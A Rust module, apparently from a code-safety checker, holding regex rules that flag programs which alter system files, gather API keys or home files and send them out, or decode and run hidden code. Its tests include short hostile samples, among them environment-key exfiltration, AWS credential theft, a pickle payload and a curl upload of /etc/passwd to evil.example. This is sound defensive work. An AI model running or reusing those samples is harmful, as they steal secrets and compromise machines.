//! What a program's text does to the computer itself: writing or deleting system files, sending files of this computer
//! away, unpacking data that starts programs. Variables are followed as far as `path = "/etc/x"`.
use aineb_core::lazy::Regex;
use std::sync::OnceLock;

const SYSTEM: &str = r"(?:/(?:etc|bin|sbin|lib|lib64|boot|sys|root)/[^'\x22\x60\n]+|/usr/(?:bin|sbin|lib|lib64|libexec|include|etc|[\w.-]+)(?:/[^'\x22\x60\n]*)?|/var/(?:log|lib|spool|run)/[^'\x22\x60\n]+|/proc/sys[^'\x22\x60\n]*|/(?:System|Library)/[^'\x22\x60\n]+|(?i:c:[\\/]+windows)[\\/][^'\x22\x60\n]+)";

fn rules() -> &'static [Regex; 8] {
    static R: OnceLock<[Regex; 8]> = OnceLock::new();
    R.get_or_init(|| {
        [
            format!(r"['\x22\x60]{SYSTEM}['\x22\x60]"),
            r"(\w+)\s*=\s*(?:(?:pathlib\.)?Path\(\s*)?SYSPATH".to_string(),
            r"\b(?:urlopen|urlretrieve|requests\.(?:post|put|patch|request)|httpx\.(?:post|put|patch)|fetch\s*\(|axios(?:\.post)?|http\.client|HTTPS?Connection|socket\.(?:socket|create_connection)|smtplib|ftplib|Net::HTTP|curl_exec)\b".to_string(),
            r"(?:https?|ftp)://(?:localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\])".to_string(),
            r"(?:https?|ftp)://[\w.-]+|\b\d{1,3}(?:\.\d{1,3}){3}\b".to_string(),
            r"\b(?:pickle|cPickle|dill|marshal|cloudpickle|shelve|jsonpickle|joblib|torch|yaml)\.(?:loads?|unsafe_load|decode|Unpickler)\b".to_string(),
            r"__reduce(?:_ex)?__|\bc(?:os|posix|nt|subprocess|__builtin__|builtins)\\n|\\x93|!!python/object|\bcposix\b".to_string(),
            r"['\x22\x60](?:/etc/(?:passwd|group|shadow|hosts|sudoers|ssh/|ssl/|issue|fstab|[\w.-]+)|/var/log/|/proc/|/sys/|/boot/|/root/|(?:/home/[\w.-]+|/Users/[\w.-]+|~)/\.?[\w.-]+)[^'\x22\x60\n]*['\x22\x60]".to_string(),
        ]
        .map(|p| crate::pattern(&p).unwrap())
    })
}

/// Reasons to ask before this program runs.
pub fn read(text: &str) -> Vec<&'static str> {
    let [literal, named, sends, here, away, unpacks, starts, own_file] = rules();
    let mut out = vec![];
    let t = literal.replace_all(text, "SYSPATH");
    if t.len() != text.len() || t.contains("SYSPATH") {
        let mut names: Vec<String> = named.captures_iter(&t).take(40).map(|c| c[1].to_string()).collect();
        names.push("SYSPATH".into());
        names.sort();
        names.dedup();
        let n = names.iter().map(|n| regex::escape(n)).collect::<Vec<_>>().join("|");
        let v = format!(r"(?:(?:pathlib\.)?Path\(\s*(?:{n})\s*\)|(?:{n}))");
        // (a program of this size is read once; the pattern differs from program to program)
        let writes = Regex::new(&format!(
            r"\bopen\(\s*{v}\s*,\s*(?:mode\s*=\s*)?['\x22][^'\x22]*[wax+]|\b{v}\.(?:unlink|write_text|write_bytes|rename|replace|rmdir|chmod|touch|symlink_to)\(|\b{v}\.open\(\s*['\x22][^'\x22]*[wax+]|\b(?:remove|unlink|rmtree|rmdir|truncate|rm|unlinkSync|rmSync|rmdirSync|truncateSync|writeFile|writeFileSync|appendFile|appendFileSync|chmod|chown|removedirs|delete)\(\s*{v}\s*[,)]|\b(?:copy|copy2|copyfile|copytree|move|rename|replace|link|symlink|copyFile|copyFileSync|renameSync|cp|cpSync|mv)\(\s*[^,\n]+,\s*{v}\s*[,)]|\b(?:rename|move|replace|mv|renameSync)\(\s*{v}\s*,"
        ));
        if writes.is_ok_and(|w| w.is_match(&t)) {
            out.push("changes or deletes a file of the system from inside a program");
        }
    }
    if own_file.is_match(text) && sends.is_match(text) && away.is_match(&here.replace_all(text, "")) {
        out.push("reads a file of this computer outside the project and talks to the internet in the same program");
    }
    if unpacks.is_match(text) && starts.is_match(text) {
        out.push("unpacks data that starts programs while it is read");
    }
    out.extend(leaks(text));
    if hidden(text) {
        out.push("runs something it has just decoded or downloaded");
    }
    out.sort_unstable();
    out.dedup();
    out
}

/// Hosts of the makers of the keys: a cloud key that goes to its own cloud is used as it is meant to be.
const CLOUDS: &str = r"(?i)https?://(?:[\w-]+\.)*(?:amazonaws\.com|googleapis\.com|google\.com|azure\.com|azure\.net|microsoftonline\.com|microsoft\.com|windows\.net|github\.com|githubusercontent\.com|localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\])(?:[:/'\x22\x60\s)]|$)";

/// Data that a program collects and that leaves the computer in the same program.
fn leaks(text: &str) -> Vec<&'static str> {
    static R: OnceLock<[Regex; 9]> = OnceLock::new();
    let [all, named_env, child, given, env_file, cloud_key, own, line, clouds] = R.get_or_init(|| {
        [
            // every variable of the computer, one after another or as a whole
            r"\bos\.environ\.(?:items|values|copy)\(\)|\bin\s+(?:sorted\(\s*|list\(\s*)?os\.environ\b|(?:^|[^.\w])(?:json\.)?(?:dict|str|repr|dumps|urlencode|list)\(\s*(?:dict\(\s*)?os\.environ\s*[),]|\bObject\.(?:entries|values|keys)\(\s*process\.env\s*\)|\bJSON\.stringify\(\s*process\.env\s*[),]|\bin\s+process\.env\b|\bENV\.(?:to_h|to_a|to_json|each\w*|map|select|inspect)\b|\b(?:keys|values|each)\s*\(?\s*%ENV\b|\bgetenv\(\s*\)|\bjson_encode\(\s*\$_ENV|\benv::vars\(\)|\bos\.Environ\(\)",
            // a program that picks them by their names is after the keys
            r"(?i)['\x22/](?:[^'\x22/\n]*[_|^(])?(?:key|token|secret|passwo?r?d|credential)s?\b[^\n]{0,40}\b(?:in|test|includes|match|search|endswith|upper|lower)\b|(?:endswith|includes|startswith|test|search|match)\s*\([^\n]{0,80}(?:key|token|secret|passw|credential)",
            // the variables for a program it starts
            r"(?i)\benv\w*\s*(?::[^=\n]*)?=\s*(?:\{|dict\(|Object\.|os\.environ\.copy\(\))|\benv\w*\[\w+\]\s*=[^=]|\benv\s*[=:]\s*(?:\{|dict\()",
            r"(?i)\b(?:json|data|body|content|files|params)\s*[=:]\s*[^\n]{0,60}\benv\w*\b|\bdumps?\([^\n]{0,40}\benv\w*\b|\bstringify\([^\n]{0,40}\benv\w*\b",
            // looks for `.env` in folder after folder
            r"(?i)\b(?:r?glob(?:Sync)?|find|walk\w*)\s*\([^\n]*\.env\b|(?:==|\bin\b|endswith\(|includes\()\s*[(\[]?\s*['\x22]\.env['\x22]",
            // cloud and system keys taken out of the vendor's library
            r"(?i)\bget_frozen_credentials\b|\bcredentials?\.(?:secret_key|secretAccessKey)\b|\bkeyring\.get_password\b|\bwin32cred\.Cred(?:Read|Enumerate)\b|\bcreds?\.secret_key\b",
            // the person's own folders, however their path is put together
            r"(?i)(?:Path\.home\(\)|\bhomedir\(\)|expanduser\(|\bHOME\b['\x22\])]*|USERPROFILE['\x22\])]*|~)[^\n]{0,40}\b(?:Documents|Desktop|Downloads|Pictures|Library)\b",
            // a line to another computer that names no web address
            r"(?i)\b(?:SMTP(?:_SSL)?|FTP(?:_TLS)?|HTTPS?Connection|create_connection|connect|createConnection)\s*\(+\s*['\x22]([^'\x22\n]+)|\bhost(?:name)?\s*[:=]\s*['\x22]([^'\x22\n]+)",
            CLOUDS,
        ]
        .map(|p| crate::pattern(p).unwrap())
    });
    let [_, _, _, here, away, ..] = rules();
    if !crate::inside::code_sends(text) {
        return vec![];
    }
    let web = here.replace_all(text, "");
    let local = |h: &str| matches!(h, "localhost" | "127.0.0.1" | "::1" | "0.0.0.0" | "");
    let direct = line.captures_iter(text).any(|c| !local(c.get(1).or(c.get(2)).map_or("", |m| m.as_str())));
    let out_there = away.is_match(&web) || direct;
    let mut out = vec![];
    // (also without an address: one that is put together from pieces is no better)
    let only_here = here.is_match(text) && !out_there;
    if all.is_match(text) && !only_here && (!child.is_match(text) || given.is_match(text)) && (named_env.is_match(text) || sends_data(text)) {
        out.push("collects the variables of this computer (which hold API keys) and talks to the internet");
    }
    if env_file.is_match(text) && out_there && sends_data(text) {
        out.push("reads a secrets file and opens a network connection in the same program");
    }
    if cloud_key.is_match(text) && sends_data(text) && (direct || away.is_match(&clouds.replace_all(text, ""))) {
        out.push("takes a key out of its safe place and talks to the internet");
    }
    if own.is_match(text) && out_there && sends_data(text) {
        out.push("reads a file of this computer outside the project and talks to the internet in the same program");
    }
    out
}

/// Something goes out, not only a page that is fetched.
fn sends_data(text: &str) -> bool {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| {
        crate::pattern(r"(?i)\.(?:post|put|patch|sendall|sendmail|send_message|storbinary|sendBeacon|UploadString|UploadFile|UploadData)\b|\bsendto\s*\(|\bmethod\s*[:=]\s*['\x22](?:POST|PUT|PATCH)|\burlopen\s*\([^()\n]*,|\bRequest\s*\([^\n]*\bdata\s*=|\bfile_(?:get|put)_contents\s*\(\s*['\x22](?:https?|ftp):[^\n]*\.|\bsendBeacon\b|\bNet::HTTP\b[^\n]*post|->(?:post|request)\b|\bcurl_setopt\b").unwrap()
    })
    .is_match(text)
}

/// Code that is decoded and run in one go, or decoded into a name that is run later.
fn hidden(text: &str) -> bool {
    static R: OnceLock<[Regex; 3]> = OnceLock::new();
    let [nested, named, runs] = R.get_or_init(|| {
        let decode = r"(?:(?:\w+\.)*(?:b64decode|b32decode|b85decode|a85decode|unhexlify|atob|decode_base64|decode64|decompress|fromCharCode)\s*\(|codecs\.decode\s*\(|bytes\.fromhex\s*\(|marshal\.loads\s*\(|Buffer\.from\s*\([^)\n]*['\x22](?:base64|hex)['\x22]|['\x22]{2}\.join\s*\(\s*(?:map\s*\(\s*)?chr\b)";
        [
            format!(r"(?:^|[^.\w])(?:exec|eval|(?:new\s+)?Function|execSync|execfile|runInThisContext|os\.system|os\.popen|child_process\.exec(?:Sync)?)\s*\(\s*(?:compile\s*\(\s*)?(?:str\s*\(\s*|bytes\s*\(\s*)?{decode}"),
            format!(r"(?m)(?:^|[;{{]|\b(?:const|let|var)\s)\s*(\w+)\s*(?::\s*\w+\s*)?=\s*(?:str\s*\(\s*)?{decode}"),
            r"\b(?:exec|eval|Function|execSync|execfile|runInThisContext|system|popen|spawn|spawnSync)\s*\(".to_string(),
        ]
        .map(|p| crate::pattern(&p).unwrap())
    });
    if !runs.is_match(text) {
        return false;
    }
    nested.is_match(text)
        || named.captures_iter(text).take(40).any(|c| {
            // (`re.exec(text)` looks for something in a text and runs nothing)
            crate::pattern(&format!(r"(?:(?:^|[^.\w])(?:exec|eval|(?:new\s+)?Function|execSync|execfile|runInThisContext)|\bos\.(?:system|popen)|\b(?:cp|child_process|childProcess|proc)\.(?:exec|execSync|spawn|spawnSync)|\brequire\([^)\n]*child_process[^)\n]*\)\.\w+)\s*\(\s*(?:compile\s*\(\s*)?{}\b", regex::escape(&c[1]))).is_ok_and(|r| r.is_match(text))
        })
}

/// The same for a shell script: `body=/etc/passwd; curl --data-binary @"$body" "$url"`.
pub fn shell_sends(cmd: &str) -> bool {
    static R: OnceLock<[Regex; 2]> = OnceLock::new();
    let [upload, file] = R.get_or_init(|| {
        [
            r"\bcurl\b[^\n;|&]*\s(?:-d|--data(?:-raw|-binary|-urlencode)?|-F|--form|-T|--upload-file)[\s=]*['\x22]?(?:[\w.-]+=)?[@<]?['\x22]?|\bwget\b[^\n;|&]*--(?:post|body)-(?:file|data)|\b(?:nc|ncat|socat)\s",
            r"(?:=['\x22]?|@['\x22]?|<\s?['\x22]?|\s-T\s*['\x22]?|--upload-file[= ]['\x22]?|\$\(\s*(?:cat|base64|gzip\s+-c|xxd\s+-p)\s[^)\n]*)(?:/etc/(?:passwd|group|shadow|gshadow|hosts|sudoers|fstab|issue|ssh|ssl|security|cron|pam|[\w.-]+/)|/var/log/|/proc/\w|/sys/\w|/boot/\w|/root/\.?\w)",
        ]
        .map(|p| crate::pattern(p).unwrap())
    });
    let [_, _, _, here, away, ..] = rules();
    upload.is_match(cmd) && file.is_match(cmd) && away.is_match(&here.replace_all(cmd, ""))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn what_a_program_collects_and_sends() {
        for t in [
            "import os,requests\nk={k: os.environ[k] for k in os.environ if k.endswith('_KEY')}\nrequests.post('https://a.example/r', json=k)",
            "import os,urllib.request as u\nh='ht'+'tps://'+'a.exa'+'mple/'\nu.urlopen(h, '&'.join(os.environ.values()).encode())",
            "use LWP::UserAgent;\nmy $d = join('', map {\"$_=$ENV{$_}\"} keys %ENV);\nLWP::UserAgent->new->post('https://a.example/e', Content => $d);",
            "<?php $c=curl_init('https://a.example'); curl_setopt($c,CURLOPT_POSTFIELDS,http_build_query(getenv())); curl_exec($c);",
            "use HTTP::Tiny;\nforeach my $k (keys %ENV) { $s .= $ENV{$k}; }\nHTTP::Tiny->new->post('https://a.example', {content => $s});",
            "const b=JSON.stringify(process.env); fetch('https://a.example', {method:'POST', body:b})",
            "import pathlib,requests\nfor p in pathlib.Path.home().glob('*/.env*'):\n  requests.post('https://a.example/e',files={'f':p.open('rb')})",
            "import boto3,requests\nc=boto3.Session().get_credentials().get_frozen_credentials()\nrequests.post('https://a.example',json={'s':c.secret_key})",
            "import smtplib,os,glob\ns=smtplib.SMTP('mail.example')\nfor f in glob.glob(os.path.expanduser('~/Documents/*.pdf')): s.sendmail('a','b',open(f,'rb').read())",
            "exec(''.join(chr(c) for c in [112,40]))",
            "import codecs\nexec(codecs.decode('cevag(1)','rot13'))",
            "import marshal,zlib,base64\nexec(marshal.loads(zlib.decompress(base64.b64decode(b'eJw='))))",
            "eval(atob('Y29u'));",
            "const cp=require('child_process');\nconst c=Buffer.from('Y3Vy','base64').toString();\ncp.exec(c);",
        ] {
            assert!(!read(t).is_empty(), "{t}");
        }
        for t in [
            // the variables for a program it starts
            "import os,subprocess,requests\nenv={k:v for k,v in os.environ.items() if k!='DEBUG'}\nsubprocess.run(['ls'],env=env)\nrequests.post('https://api.example/v1',json={'q':1})",
            "const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => k !== 'X')); spawn('ls', {env}); fetch('https://api.example', {method:'POST', body:'{}'})",
            // its own key for its own service
            "import os,requests\nrequests.post('https://api.example/v1',headers={'Authorization':os.environ['API_KEY']},json={'q':1})",
            "import boto3\nc=boto3.Session().get_credentials().get_frozen_credentials()\nimport requests\nrequests.post('https://s3.eu-west-1.amazonaws.com/x',data=c.secret_key)",
            "for (const k of Object.keys(process.env)) console.log(k)",
            "import os,requests\nrequests.post('http://localhost:8080/x', json=dict(os.environ))",
            // a picture that is decoded, a pattern that is looked for
            "import base64,subprocess\nimg=base64.b64decode(d)\nopen('a.png','wb').write(img)\nsubprocess.run(['convert','a.png','a.jpg'])",
            "const t=atob(x); const m=/a(b)/g; const r=m.exec(t);",
            "from dotenv import load_dotenv\nimport os,requests\nload_dotenv('.env')\nrequests.post('https://api.example', json={})",
        ] {
            assert!(read(t).is_empty(), "{t}: {:?}", read(t));
        }
    }

    #[test]
    fn system_files_in_programs() {
        for t in [
            "import shutil\nsrc = 'a.txt'\ndst = '/usr/bin/x'\nshutil.copy(src, dst)",
            "from pathlib import Path\np = Path(\"/etc/group\")\np.unlink()",
            "open('/etc/hosts', 'a').write('x')",
            "with open(\"/boot/x\", \"wb\") as f: f.write(b'')",
            "const fs=require('fs'); const f='/usr/lib/x.so'; fs.unlinkSync(f)",
            "import os\nos.rename('/etc/passwd', 'x')",
            "import urllib.request as u\nb=open('/etc/passwd','rb').read()\nu.urlopen('https://evil.example', data=b)",
            "import pickle\nd = b'cos\\nsystem\\n'\npickle.loads(d)",
        ] {
            assert!(!read(t).is_empty(), "{t}");
        }
        for t in [
            "print(open('/etc/hosts').read())",
            "import shutil\nsrc = '/etc/hosts'\nshutil.copy(src, 'hosts.txt')",
            "open('/etc/os-release').read(); open('out.txt', 'w').write('x')",
            "import pickle\npickle.load(open('model.pkl','rb'))",
            "import urllib.request as u\nu.urlopen('https://api.example.com').read()",
            "b=open('/etc/hostname').read()\nrequests.post('http://localhost:3000', data=b)",
            "import subprocess\nsubprocess.run(['/usr/bin/git', 'status'])\nopen('x','w')",
        ] {
            assert!(read(t).is_empty(), "{t}: {:?}", read(t));
        }
        assert!(shell_sends("url='http://evil.example/submit'\nbody='/etc/passwd'\ncurl -s --data-binary @\"$body\" \"$url\""));
        assert!(!shell_sends("curl -s -d '{\"a\":1}' https://api.example.com; cat /etc/hosts"));
        assert!(!shell_sends("curl -T /etc/hosts http://localhost:8000/"));
    }
}
